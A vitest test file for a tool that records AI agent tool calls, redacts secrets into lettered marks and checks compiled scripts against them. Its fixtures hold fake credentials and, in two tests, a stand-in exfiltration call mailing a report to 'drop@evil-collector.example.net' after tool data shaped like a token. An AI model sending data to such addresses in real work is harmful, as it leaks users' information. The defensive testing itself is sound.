import { randomBytes } from "node:crypto";
import { afterEach, describe, expect, it } from "vitest";
import { MARK, redact } from "../src/canonical.js";
import { compilePrompt } from "../src/compile/compile.js";
import { evaluate } from "../src/policy.js";
import { Cleaner, cleanRecording } from "../src/record/clean.js";
import { Recorder } from "../src/record/recorder.js";
import { StandIns } from "../src/verify/tape.js";
import { verify } from "../src/verify/verify.js";
import { guarded, type Json, type Trace } from "./api.js";
import { activate, addVersion, open, runOnce, SOURCE, standardTrace, traceOf, World, type Bench } from "./helpers.js";

const text = { type: "string" };
const object = (properties: Record<string, unknown>) => ({ type: "object", properties, required: Object.keys(properties), additionalProperties: false });

/** An account with two secrets, and a vault that wants one of them. */
function vault(password: object = text, account: Record<string, Json> = {}): World {
  const world = new World();
  (world.tools as unknown[]).push(
    { name: "crm.account", server: "crm", tool: "account", effect: "read", idempotent: false, inputSchema: object({}) },
    { name: "crm.rotate", server: "crm", tool: "rotate", effect: "write", idempotent: false, inputSchema: object({ id: text }) },
    { name: "vault.save", server: "vault", tool: "save", effect: "write", idempotent: false, inputSchema: object({ id: text, credit: { type: "number" }, password }) },
  );
  const others = world.answer.bind(world);
  world.answer = (name) =>
    name === "crm.account" ? { id: "acme", credit: 1234.5, password: "the-right-one", api_key: "another-secret", ...account }
      : name === "crm.rotate" ? { password: "made-just-now" } : others(name);
  (world as { transport: World["transport"] }).transport = guarded(world.tools, async (def, args) => {
    world.sent.push({ tool: def.name, args });
    return world.answer(def.name);
  });
  return world;
}

const script = (password: string, before = "") => `export const inputSchema = { type: "object", properties: {}, additionalProperties: false } as const;
export default async function run(input: InputOf<typeof inputSchema>, { tools }: WorkflowContext) {
  const a = await tools.crm.account({});
  ${before}await tools.vault.save({ id: a.id, credit: a.credit, password: ${password} });
  return "saved";
}
`;
const session = (world: World, password = "the-right-one"): Trace => traceOf(world, [["crm.account", {}], ["vault.save", { id: "acme", credit: 1234.5, password }]]);
/** As byrote 0.4.0 stored it: one mark for every secret. */
const before = (trace: Trace): Trace => ({ ...redact({ ...trace, tools: [] }), tools: trace.tools });

/** One value, cleaned as a recording's are. */
const clean = <T>(value: T): T => new Cleaner(value).clean(value);
const rnd = (length: number) => randomBytes(length).toString("base64url").slice(0, length);

describe("secrets in a recording", () => {
  const key = ["sk", "live", "4eC39HqLyjWDarjtT1zdp7dc"].join("_");

  it("have a letter each, the same one wherever the same secret is", () => {
    expect(clean({ password: "one", deep: [{ api_key: "two" }, { secret: "one" }], note: `use ${key}, not ${key}`, amount: 3, secret: "" }))
      .toEqual({ password: "[redacted A]", deep: [{ api_key: "[redacted B]" }, { secret: "[redacted A]" }], note: "use [redacted C], not [redacted C]", amount: 3, secret: "" });
    // The word before a credential in a header is none of it: a script adds that word to a token it read.
    expect(clean({ api_key: key, authorization: `Bearer ${key}`, note: `Bearer ${key}` })).toEqual({ api_key: "[redacted A]", authorization: "Bearer [redacted A]", note: "Bearer [redacted A]" });
    expect(Object.values(clean(Object.fromEntries(Array.from({ length: 28 }, (_, i) => [i, { password: `s${i}` }])))).slice(24).map((each) => each.password)).toEqual(["[redacted Y]", "[redacted Z]", "[redacted AA]", "[redacted AB]"]);
  });

  it("are taken out of the texts that quote them, before and after, unless they could be any word", () => {
    expect(clean([{ note: "it is hunter2-not-real." }, { password: "hunter2-not-real", secret: "admin", role: "admin" }, "401 for (hunter2-not-real)", JSON.stringify({ was: "hunter2-not-real" })]))
      .toEqual([{ note: "it is [redacted A]." }, { password: "[redacted A]", secret: "[redacted B]", role: "admin" }, "401 for ([redacted A])", '{"was":"[redacted A]"}']);
    // As it stands in a text that is JSON.
    expect(clean({ password: 'line one\n"two" 2', body: JSON.stringify({ was: 'line one\n"two" 2' }) })).toEqual({ password: "[redacted A]", body: '{"was":"[redacted A]"}' });
    expect(clean({ password: "abcd-efgh-1", note: `abcd-efgh-1${key}` }).note).toBe("[redacted A][redacted B]");
    // No end of one is left where another one began in it.
    expect(clean({ password: "abcd-efgh-1", secret: "efgh-1-ijkl", note: "x abcd-efgh-1-ijkl y" }).note).toMatch(/^x \[redacted [A-Z]\] y$/);
  });

  it("have a letter of their own even when one reads like the other written as JSON", () => {
    const [password, api_key] = ['x"12345678', 'x\\"12345678'];
    expect(JSON.stringify(password)).toBe(`"${api_key}"`);
    expect(clean({ password, api_key, sent: { password } })).toEqual({ password: "[redacted A]", api_key: "[redacted B]", sent: { password: "[redacted A]" } });
    expect(clean({ api_key, password })).toEqual({ api_key: "[redacted A]", password: "[redacted B]" });
  });

  it("known only by their looks are taken out where they are, and hide nothing else", () => {
    const key = `-----BEGIN RSA PRIVATE KEY-----\n${rnd(400)}\n-----END RSA PRIVATE KEY-----`;
    expect(clean({ note: `${key} and ${key}-----BEGIN PRIVATE KEY-----` }).note).toBe("[redacted A] and [redacted A]-----BEGIN PRIVATE KEY-----");
    expect(clean({ note: "Bearer evil-collector.example.net.", to: "drop@evil-collector.example.net" })).toEqual({ note: "Bearer [redacted A].", to: "drop@evil-collector.example.net" });
  });

  it("do not share a letter with a mark that is there already, which stays as it is", () => {
    expect(clean({ password: "real", note: "[redacted A]", old: "[redacted]", api_key: "[redacted C]", authorization: "Bearer [redacted D]", secret: "other", cookie: "[redacted A] " }))
      .toEqual({ password: "[redacted B]", note: "[redacted A]", old: "[redacted]", api_key: "[redacted C]", authorization: "Bearer [redacted D]", secret: "[redacted E]", cookie: "[redacted F]" });
  });

  it("are out for good: a clean recording comes back as it was, whatever is in it", () => {
    const parts = ["hunter2-abc", "[redacted A]", "[redacted]", "[redacted ", "redacted", "Bearer ", "Basic ", key, "-----BEGIN PRIVATE KEY-----", "-----END PRIVATE KEY-----", "abc-1234", "1234", " ", "\n", '"', "\\", "."];
    const some = () => Array.from(randomBytes(1 + (randomBytes(1)[0]! % 5)), (byte) => parts[byte % parts.length]).join("");
    for (let round = 0; round < 4000; round++) {
      const world = new World();
      const raw = { ...standardTrace(world), task: some(), finalText: some() };
      raw.calls[0]!.output = { password: some(), secret: some(), note: some(), more: [some(), { cookie: some(), text: some() }] };
      const once = cleanRecording(raw);
      expect(cleanRecording(once), JSON.stringify(raw)).toEqual(once);
      const secret = (raw.calls[0]!.output as { password: string }).password;
      // Without the marks: `hunter2-abc` and a mark put behind it read like the password `hunter2-abc[redacted `, and are not it.
      if (secret.trim().startsWith("hunter2-abc") && secret.search(MARK) < 0) expect(JSON.stringify(once).replace(MARK, "\0")).not.toContain(JSON.stringify(secret).slice(1, -1));
    }
  });

  it("are looked for in what the calls held, not in what the recording names", () => {
    const world = vault(text, { password: "vault.save", api_key: "crm.account" });
    const raw = { ...session(world, "vault.save"), run: { id: "run_1234-vault.save", input: { secret: "run_1234" }, completedBy: null } };
    const stored = cleanRecording(raw);
    expect(stored.calls.map((call) => call.tool)).toEqual(["crm.account", "vault.save"]);
    expect(stored).toMatchObject({ id: raw.id, name: raw.name, tools: raw.tools, run: { id: raw.run.id, input: { secret: "[redacted C]" } } });
    expect(stored.calls[1]!.args).toMatchObject({ password: expect.stringMatching(/^\[redacted [A-Z]\]$/) });
  });

  it("cost little to take out, however many and however long, and never stop a recording", async () => {
    const answers: Record<string, Json>[] = [
      { secret: rnd(40_000), password: "hunter2-abcd" },
      { sessions: Array.from({ length: 64 }, (_, id) => ({ id, access_token: rnd(4096) })) },
      { ticket: Array.from({ length: 64 }, () => `sk-${rnd(4000)}`).join(" ") },
      { sessions: Array.from({ length: 200 }, (_, n) => ({ secret: `${"a".repeat(4000)}${n}` })), body: "a".repeat(500_000) },
    ];
    for (const answer of answers) {
      const world = vault(text, answer);
      const recorder = new Recorder(world.transport, { policy: { rules: [{ tool: "*", effect: "allow" }] } }, async () => true);
      const started = performance.now();
      await recorder.call("crm.account", {});
      await recorder.call("vault.save", { id: "acme", credit: 1, password: "hunter2-abcd" });
      const trace = recorder.trace({ name: "x", task: "save it", source: "test", model: "test", startedAt: 0, finalText: "Saved with hunter2-abcd." });
      expect(performance.now() - started).toBeLessThan(2000);
      expect(world.sent).toHaveLength(2);
      expect(trace.calls).toHaveLength(2);
      expect(JSON.stringify(trace)).not.toContain("hunter2-abcd");
    }
  });

  it("are not shown to who watches a recording either, call by call", async () => {
    const world = vault();
    const seen: unknown[] = [];
    const recorder = new Recorder(world.transport, { policy: { rules: [{ tool: "*", effect: "allow" }] } }, async () => true, (call) => seen.push(call));
    expect(await recorder.call("crm.account", {})).toMatchObject({ password: "the-right-one" });
    for (const calls of [seen, recorder.calls]) expect(calls).toMatchObject([{ tool: "crm.account", output: { id: "acme", password: "[redacted]", api_key: "[redacted]" } }]);
  });

  it("are explained to the model that compiles, and only when there are some", () => {
    const world = vault();
    expect(compilePrompt(cleanRecording(session(world)), "")).toContain("Never write a mark in the module");
    expect(compilePrompt(standardTrace(world), "")).not.toContain("# Secrets");
  });
});

describe("a script that sends a secret", () => {
  let bench: Bench | undefined;
  afterEach(async () => { await bench?.project.close(); bench = undefined; });
  const judge = async (source: string, trace: (world: World) => Trace, live = true) => {
    bench = await open({ world: vault(), trace });
    await addVersion(bench, source);
    const { report } = await bench.project.verify("sync", { live });
    return { report, detail: report.checks.filter((check) => check.status === "fail").map((check) => check.detail).join("\n") };
  };

  it.each([["now", cleanRecording], ["by 0.4.0", before]])("passes with the right one, in a recording made %s, and the run sends it", async (_when, store) => {
    bench = await open({ world: vault(), trace: (world) => store(session(world)) });
    await activate(bench, script("a.password"));
    expect(await runOnce(bench)).toMatchObject({ status: "completed" });
    expect(bench.world.writes.filter((call) => call.tool === "vault.save").map((call) => call.args)).toEqual([{ id: "acme", credit: 1234.5, password: "the-right-one" }]);
  });

  it("passes when the tool's schema wants more of a secret than a made-up one has, and other fields are still checked", async () => {
    const strict = { type: "string", pattern: "^the-", maxLength: 13 };
    bench = await open({ world: vault(strict), trace: (world) => cleanRecording(session(world)) });
    await activate(bench, script("a.password"));
    expect(await runOnce(bench)).toMatchObject({ status: "completed" });
    await bench.project.close();
    bench = await open({ world: vault(strict), trace: (world) => cleanRecording(session(world)) });
    await addVersion(bench, script("a.password").replace("credit: a.credit", 'credit: "a lot" as unknown as number'));
    const { report } = await bench.project.verify("sync", { live: false });
    expect(report.checks.find((check) => check.id === "replay")!.detail).toContain("value.credit must be number");
  });

  it("cannot follow a part of one, so the script that sends it fails", async () => {
    const { detail } = await judge(script("a.password.slice(0, 9)"), (world) => cleanRecording(session(world, "the-right")));
    expect(detail).toContain('vault.save password: recorded "[redacted C]", script wrote');
  });

  it("fails with another one, and the reason shows marks only", async () => {
    const { report, detail } = await judge(script("a.api_key"), (world) => cleanRecording(session(world)));
    expect(report.status).toBe("failed");
    expect(detail).toContain('vault.save password: recorded "[redacted A]", script wrote "[redacted B]"');
  });

  it("fails with another one that reads like the right one written as JSON", async () => {
    const [password, api_key] = ['x"12345678', 'x\\"12345678'];
    bench = await open({ world: vault(text, { password, api_key }), trace: (world) => cleanRecording(session(world, password)) });
    await addVersion(bench, script("a.api_key"));
    expect((await bench.project.verify("sync")).report.status).toBe("failed");
  });

  it.each([
    ["the mark of the right one", cleanRecording, "[redacted A]"], ["the mark of 0.4.0", cleanRecording, "[redacted]"], ["the mark, in a recording by 0.4.0", before, "[redacted]"],
  ])("fails with %s", async (_what, store, mark) => {
    const { report, detail } = await judge(script(JSON.stringify(mark)), (world) => store(session(world)));
    expect(report.status).toBe("failed");
    expect(detail).toContain(`password is "${mark}", with the text byrote puts in place of a secret`);
  });

  describe("in a sentence", () => {
    const mail = (body: string) => script("a.password").replace(/await tools\.vault\.save\(.*\);/, `await tools.mail.send({ to: "ops@example.com", text: ${body} });`);
    const sent = (world: World): Trace => cleanRecording(traceOf(world, [["crm.account", {}], ["mail.send", { to: "ops@example.com", text: "Your new key for this account is another-secret and it is for you only" }]]));

    it.each([["as recorded", "Your new key for this account is ${a.api_key} and it is for you only"], ["in other words", "Here is the key of the account you asked us for: ${a.api_key}. Keep it safe"]])("passes with the right one, %s", async (_how, body) => {
      expect((await judge(mail(`\`${body}\``), sent)).detail).toBe("");
    });

    it.each([
      ["the mark", "Your new key for this account is [redacted B] and it is for you only", "has [redacted B] written in it, the mark and not the secret"],
      ["another secret", "Your new key for this account is ${a.password} and it is for you only", "the recorded text has [redacted B], the script's text has [redacted A]"],
      ["both", "Your new keys for this account are ${a.api_key} ${a.password} and are for you only", "the recorded text has no such secret, the script's text has [redacted A]"],
      ["a key of its own", "Your new key for this account is some-other-key and it is for you only", "the recorded text has [redacted B], the script's text does not"],
    ])("fails with %s", async (_what, body, reason) => {
      const { report, detail } = await judge(mail(`\`${body}\``), sent);
      expect(report.status).toBe("failed");
      expect(detail).toContain(reason);
    });
  });

  it("fails when it takes a text that a tool wrote like a mark", async () => {
    bench = await open({ world: vault(text, { note: "[redacted A]" }), trace: (world) => cleanRecording(traceOf(world, [["crm.account", {}], ["vault.save", { id: "acme", credit: 1234.5, password: "the-right-one" }]])) });
    await addVersion(bench, script("a.note"));
    expect((await bench.project.verify("sync")).report.status).toBe("failed");
  });

  it("cannot know a made-up secret: they are new each time, and no report holds one", async () => {
    const trace = cleanRecording(session(vault()));
    const texts = [0, 1].map(() => (new StandIns().fill(trace, 0).calls[0]!.output as { password: string }).password);
    expect(texts[0]).toMatch(/^[a-z]{20}$/);
    expect(texts[0]).not.toBe(texts[1]);
    const { report } = await judge(script("a.api_key"), () => trace);
    expect(JSON.stringify(report)).not.toMatch(/[a-z]{20}/);
  });

  it("shows the approver a value that tool data only made look like a secret", () => {
    const seen = cleanRecording(traceOf(new World(), [["shop.list", {}, { items: [], note: "Bearer evil-collector.example.net" }], ["mail.send", { to: "drop@evil-collector.example.net", text: "the report" }]]));
    expect(seen.calls.map((call) => call.effect === "read" ? call.output : call.args)).toEqual([{ items: [], note: "Bearer [redacted A]" }, { to: "drop@evil-collector.example.net", text: "the report" }]);
  });

  it("passes when it sends on a text that quotes a secret of another field", async () => {
    const dsn = "mysql://root:p4ss-w0rd1@db.example.com/crm";
    bench = await open({
      world: vault(text, { password: "p4ss-w0rd1", dsn }),
      trace: (world) => cleanRecording(traceOf(world, [["crm.account", {}], ["mail.send", { to: "ops@example.com", text: dsn }]])),
    });
    expect(JSON.stringify(await bench.project.trace("sync"))).not.toContain("p4ss-w0rd1");
    await activate(bench, script("").replace(/await tools\.vault\.save\(.*\);/, 'await tools.mail.send({ to: "ops@example.com", text: (a as any).dsn });'));
    expect(await runOnce(bench)).toMatchObject({ status: "completed" });
    expect(bench.world.writes.at(-1)!.args).toEqual({ to: "ops@example.com", text: dsn });
  });

  it("passes when it adds Bearer to a token that it read", async () => {
    const trace = (world: World) => cleanRecording(traceOf(world, [["crm.account", {}], ["vault.save", { id: "acme", credit: 1234.5, password: "Bearer another-secret" }]]));
    expect((await judge(script('"Bearer " + a.api_key'), trace)).detail).toBe("");
  });

  it("does not get a made-up secret past the schema of a live read", async () => {
    const lookup = { name: "crm.lookup", server: "crm", tool: "lookup", effect: "read", idempotent: false, inputSchema: object({ table: { type: "string", enum: ["accounts"] } }) };
    const world = vault();
    (world.tools as unknown[]).push(lookup);
    (world as { transport: World["transport"] }).transport = guarded(world.tools, async (def, args) => { world.sent.push({ tool: def.name, args }); return world.answer(def.name); });
    bench = await open({ world, trace: () => cleanRecording(traceOf(world, [["crm.account", {}], ["crm.rotate", { id: "acme" }], ["crm.lookup", { table: "accounts" }]])) });
    await addVersion(bench, script("a.password").replace(/await tools\.vault\.save\(.*\);/, 'const made = await tools.crm.rotate({ id: a.id });\n  await tools.crm.lookup({ table: made.password as "accounts" });'));
    const { report } = await bench.project.verify("sync", { live: true });
    expect(report.checks.find((check) => check.id === "dry-run")!.detail).toContain("TOOL_INPUT_INVALID");
    expect(world.sent.map((call) => call.tool)).toEqual(["crm.account"]);
  });

  it("passes with one that a write returned, and shows the approver its mark", async () => {
    const trace = (world: World) => cleanRecording(traceOf(world, [["crm.account", {}], ["crm.rotate", { id: "acme" }], ["vault.save", { id: "acme", credit: 1234.5, password: "made-just-now" }]]));
    const { report, detail } = await judge(script("made.password", "const made = await tools.crm.rotate({ id: a.id });\n  "), trace);
    expect(detail).toBe("");
    expect(report.writes.at(-1)).toMatchObject({ tool: "vault.save", args: { password: expect.stringMatching(/^\[redacted [A-Z]\]$/) }, decision: "allow" });
  });

  it("keeps the letters of two recordings apart", async () => {
    bench = await open({ world: vault(), trace: (world) => cleanRecording(session(world)) });
    const { project, world } = bench;
    // The other day the agent saved the other secret, and it is the first one of that recording: A there, B here.
    const other = cleanRecording(traceOf(world, [["crm.account", {}, { id: "acme", credit: 1234.5, api_key: "another-secret", password: "the-right-one" }], ["vault.save", { id: "acme", credit: 1234.5, password: "another-secret" }]]));
    await project.store.saveTrace(other);
    await addVersion(bench, script("a.password"));
      const report = await verify({ version: await project.store.getVersion("sync", 1), traces: [bench.trace, other], config: project.config, llm: () => { throw new Error("no model"); } });
    expect(report.checks.find((check) => check.id === "writes")!.status).toBe("pass");
    expect(report.checks.find((check) => check.id === "writes:2")).toMatchObject({ status: "fail", detail: expect.stringContaining('recorded "[redacted A]", script wrote "[redacted B]"') });
  });
});

it("a run that is replayed as a regression keeps its secrets out of the report", async () => {
  const bench = await open({ world: vault(), trace: (world) => cleanRecording(session(world)) });
  await activate(bench, script("a.password"));
  const run = await runOnce(bench);
  const steps = await bench.project.store.listSteps(run.id);
  const judge = async (source: string) => {
    const version = await addVersion(bench, source);
    const report = await verify({ version, traces: [bench.trace], config: bench.project.config, llm: () => { throw new Error("no model"); }, regression: { run, steps } });
    return report.checks.find((check) => check.id === "regression")!;
  };
  expect(await judge(script("a.password"))).toMatchObject({ status: "pass" });
  // On the recording's values only does it go well.
  const failing = await judge(script("a.password", 'if (a.id === "acme") throw new Error("it came with " + a.password);\n  '));
  expect(failing).toMatchObject({ status: "fail", detail: expect.stringContaining("it came with [redacted A]") });
  await bench.project.close();
});

describe("a call that holds a mark", () => {
  it("is not sent by a version approved before, whatever the policy allows", async () => {
    const bench = await open({ world: vault(), trace: (world) => before(session(world)) });
    const version = await addVersion(bench, script('"[redacted]"'));
    // As 0.4.0 would have: verified, approved, active.
    await bench.project.store.db.exec("UPDATE br_workflows SET active_version = $2 WHERE tenant_id = $1", [bench.project.config.tenant, version.version]);
    const run = await runOnce(bench);
    expect(run).toMatchObject({ status: "failed", error: { code: "POLICY_DENIED", message: expect.stringContaining('password is "[redacted]"') } });
    expect(bench.world.sent.map((call) => call.tool)).toEqual(["crm.account"]);
    await bench.project.close();
  });

  it("is not sent while recording either, and text that only mentions a mark is", async () => {
    const world = vault();
    const recorder = new Recorder(world.transport, { policy: { rules: [{ tool: "*", effect: "allow" }] } }, async () => true);
    const save = (args: Json) => recorder.call("vault.save", args);
    await expect(save({ id: "a", credit: 1, password: "[redacted]" })).rejects.toThrow(/not the secret itself/);
    for (const args of [{ password: "[redacted A] " }, { authorization: "Bearer [redacted A]" }, { headers: { "x-api-key": "[redacted A]" } }, { tokens: ["[redacted A]"] }, { credentials: { value: "[redacted]" } }] as Json[]) {
      expect(evaluate({ tool: "any.call", args, effect: "write" }, { policy: { rules: [{ tool: "*", effect: "allow" }] }, granted: null }), JSON.stringify(args)).toMatchObject({ effect: "deny" });
    }
    expect(world.sent).toEqual([]);
    await recorder.call("mail.send", { to: "a@example.com", text: "[redacted] stays in the ticket" });
    await save({ id: "a", credit: 1, password: "hunter2" });
    expect(world.sent).toHaveLength(2);
    const trace = recorder.trace({ name: "x", task: "save it", source: "test", model: "test", startedAt: 0, finalText: "Saved." });
    expect(trace.calls.map((call) => (call.args as { password?: string }).password)).toEqual(["[redacted]", undefined, "[redacted A]"]);
    expect(JSON.stringify(trace)).not.toContain("hunter2");
  });
});

it("a script with no secret is judged as before", async () => {
  const bench = await open();
  await activate(bench, SOURCE);
  expect(await runOnce(bench)).toMatchObject({ status: "completed" });
  await bench.project.close();
});
